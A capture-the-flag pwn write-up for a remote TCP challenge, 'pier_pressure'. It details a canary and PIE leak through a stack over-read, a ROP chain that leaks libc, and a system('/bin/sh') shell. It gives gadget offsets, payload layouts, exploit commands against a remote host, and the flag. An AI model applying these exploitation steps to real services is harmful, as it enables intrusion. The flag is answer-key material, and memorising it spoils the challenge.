# pier_pressure — "The pier passed inspection. The inspector did not."

## Category
PWN (remote TCP service, stack overflow)

## Summary
`pier_pressure` is a PIE, full-RELRO, NX, stack-canary binary exposing a small
line-oriented "pier maintenance terminal" over TCP. Three commands operate on the
same 40-byte stack buffer inside `terminal()` (`0x1382`):

| Command | Behaviour | Bug |
|---|---|---|
| `NOTE <n>` | `read(n)` into `buf`, `n <= 0x28` | safe |
| `PREVIEW <m>` | `write(1, buf, m)`, `m <= 0x48` | **stack over-read** past the canary |
| `FILE <k>` | `read(k)` into `buf`, `k <= 0xc8` | **stack overflow** past canary/rbp/RIP |
| `QUIT` | returns from `terminal()` | fires the smashed return address |

The two bugs compose into a full ASLR bypass: `PREVIEW 72` leaks the stack
canary, the saved `rbp`, and the saved return address into `main()`
(`pie_base + 0x16a1`). `FILE` then overwrites the canary (re-armed with the leak),
saved `rbp`, and saved RIP. A 3-pop gadget at `0x12f3`
(`pop rdi ; pop rsi ; pop rdx ; ret`) plus `write@plt` leaks `write@got`, giving
the libc base against the shipped Debian 12 / glibc 2.36 libc. Returning back into
`terminal()` (`0x1382`) restarts the loop for a second round, which calls
`system("/bin/sh")` and reads `/run/challenge/flag`.

## Steps
1. **Recon:** `file`/`readelf` — PIE, Full RELRO (`BIND_NOW`), NX, canary; only
   PLT imports are `read/write/strlen/strncmp/strtol/memset/setvbuf`.
2. **Reverse `terminal()` @ `0x1382`:** buffer at `rbp-0x30`, canary at `rbp-0x8`.
   `PREVIEW` caps at `0x48` (72) → 32 bytes of over-read beyond the 40-byte
   buffer. `FILE` caps at `0xc8` (200) into the same buffer → overflow.
3. **Leak (stage 1):** `PREVIEW 72` → canary `[40:48]`, saved rbp `[48:56]`,
   saved RIP `[56:64]`; `pie_base = saved_rip - 0x16a1`.
4. **Libc leak (stage 2):** `FILE` payload
   `"A"*40 + canary + rbp + [pop3, 1, write@got, 8, write@plt, terminal]`,
   then `QUIT` → prints 8 bytes of `write`'s libc address and re-enters the loop.
5. **Shell (stage 3):** `libc_base = write - libc.symbols['write']`;
   `FILE` payload `"A"*40 + canary + rbp + [pop3, /bin/sh, 0, 0, ret, system]`,
   then `QUIT` → `system("/bin/sh")`.
6. `cat flag` in `/run/challenge`.

Key addresses: `terminal=0x1382`, `pop rdi;pop rsi;pop rdx;ret=0x12f3`,
`ret=0x12f6`, saved-RIP offset `0x16a1`. Shipped libc: Debian 12
`2.36-9+deb12u14` (`system=0x4c490`, `/bin/sh=0x197031`, `write=0xf8340`).

## Reproduce
```bash
# local (uses the shipped loader + libc)
/home/tong/AI/hexstrike-ai/venv/bin/python3 CTF-mekonglance/pwn/4/exploit.py --local

# remote
/home/tong/AI/hexstrike-ai/venv/bin/python3 CTF-mekonglance/pwn/4/exploit.py \
    --host 47.131.225.172 --port 19102
# add --interactive for a manual shell
```

## Flag
`LMC{inspection_notes_overflowed_the_pier}`
